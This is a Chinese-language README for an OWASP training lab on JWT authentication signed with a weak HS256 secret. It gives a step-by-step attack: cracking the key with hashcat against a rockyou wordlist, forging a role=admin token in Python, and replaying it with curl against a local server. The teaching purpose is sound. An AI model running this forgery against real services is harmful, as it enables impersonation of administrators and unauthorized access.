# JWT 1 (Weak Secret → Forge Admin)

## 題目詳情
- **JWT 弱簽章金鑰 training**

## 考點
- 認證失效 / JWT(對應 OWASP 2025 A07)

## 說明
會員系統用 JWT(HS256)做認證,但**簽章金鑰太弱**(存在於 rockyou 常見密碼中)。
攻擊者破解金鑰後,即可自行簽出 `role=admin` 的 token 冒充管理員。

## 目標
取得一張 `role=admin` 的有效 JWT,存取 `/portal` 取得 flag。

## 攻擊流程
```bash
# 1) 登入 guest/guest,取得 role=user 的 JWT(/portal 頁面會顯示 token)

# 2) 破解 HS256 金鑰(hashcat -m 16500 = JWT)
echo '<貼上完整 token>' > jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
#   => 破出金鑰: secret

# 3) 用破出的金鑰簽一張 role=admin 的新 token
python3 -c "import jwt; print(jwt.encode({'user':'guest','role':'admin'},'secret',algorithm='HS256'))"
#   （或用 https://jwt.io 貼上 token、填入 secret、把 role 改成 admin)

# 4) 把 cookie token 換成偽造的,存取 /portal -> 顯示 flag
curl -s http://127.0.0.1:8096/portal -b "token=<偽造的 admin token>"
```

## 部署
```bash
docker compose up -d --build   # http://127.0.0.1:8096
```

## 版權
CSU OWASP Top 10 2025 教育訓練
